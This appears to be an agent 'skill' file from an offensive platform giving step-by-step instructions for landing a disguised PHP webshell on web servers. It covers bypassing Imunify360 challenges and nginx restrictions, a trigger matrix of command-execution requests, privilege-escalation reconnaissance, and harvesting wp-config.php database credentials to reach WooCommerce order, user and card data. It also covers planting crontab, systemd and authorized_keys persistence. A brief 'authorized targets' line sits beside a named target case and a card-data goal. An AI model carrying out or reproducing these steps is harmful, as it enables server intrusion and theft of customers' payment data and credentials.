---
name: webshell
description: Invoke when a target offers a writable web directory and a PHP execution path (PATH_INFO bypass, extension whitelist gap, upload endpoint) and you want a persistent command channel without admin. Covers template selection, cookie-context delivery (Imunify360/wssplashchk and friendlies), the trigger matrix, post-landing escalation, persistence registration and cleanup.
---

# Webshell (deliverable command channel)

Only for **authorized** targets. The shell templates here are keyed, 404-disguised and framework-agnostic; everything below is about delivering and surviving the target's front layers, not about the PHP code itself.

## 0. Prerequisites — do not start without them

1. **A writable directory reachable over HTTP** (uploads month dir, cache dir, plugin asset dir). Confirmed writable ≠ confirmed executable.
2. **An execution path for that extension**: direct `.php` behind nginx usually 403s; PATH_INFO (`/file.php/x.css`) is the common bypass. Confirm with a benign probe (`a=info`) BEFORE landing anything bigger.
3. **The full front layer context**. On Imunify360/`wssplashchk` targets (vccpay case): the cookie challenge is passed in a browser context and the cookie is usually bound to the session/IP — deliver AND trigger inside the same client that cleared the challenge. A naked curl from a fresh egress IP gets the challenge page instead of the shell.

## 1. Template selection

| Landing constraint | Template |
|---|---|
| `.php` accepted | `templates/shell.php` |
| extension whitelist images-only (getimagesize checked) | `templates/shell.gif.php` (GIF89a header) + save as `.phtml` if php handles it |
| PHP < 8 | both templates are 5.6-syntax clean; do not "modernize" them with `??` |

Deploy-plan API (`POST /api/shells/deploy-plan`) fills the `__KEY__` placeholder with a random key and returns: the file content (base64), the trigger base URL, and ready-made commands. Prefer that over hand-editing.

## 2. Trigger matrix (all equivalent; key via any of `?k=`, POST `k`, header `X-C`, cookie `k`)

```
GET  /up/2026/12/x.php/thumb.css?k=KEY&a=info          # PATH_INFO + suffix camouflage
POST /up/2026/12/x.php/thumb.css                       # body: k=KEY&a=cmd&c=id
GET  /up/2026/12/x.php/thumb.css?a=cmd&c=id -H 'X-C: KEY'
cookie: k=KEY; _t=info                                 # browser console / same context
```

First request is always `a=info`: it returns php version, uid, writable checks, **disable_functions / open_basedir**. If every exec function is disabled the shell says so; fall back to FFI (auto-tried) or file-only actions (`ls/get/up`).

If 403 with a fixed body length on every trigger, you are hitting the challenge layer, not the nginx php block — go back to step 0.3.

## 3. After it answers

1. `id`, `sudo -l`, `find / -perm -4000 -type f 2>/dev/null` (bounded), kernel version → CVE.
2. `wp-config.php` → DB creds (task core: orders / users / card data via WooCommerce tables).
3. Register the shell on the platform ledger **immediately**: `shell_register` kind=webshell with the full trigger base URL as conn_ref (no secrets; key goes in the URL).
4. Every persistence you plant → `persist_register` (crontab/systemd/authorized_keys…). Cleanup is mandatory at engagement end.
5. Probe liveness with `shell_report` after each meaningful check; the operator's page also probes webshell URLs directly.

## 4. Cleanup

- `a=del` self-destructs the shell file; remove the probe files you uploaded alongside.
- `persist_report removed` for each persistence you delete; verify with a final `ls`.

## Boundaries

- Single-shell, low-frequency: this channel is for delivery/hold, not bulk work — bulk stays in worker Bash.
- Never put DB passwords or keys into conn_ref/notes; they belong in task credentials.
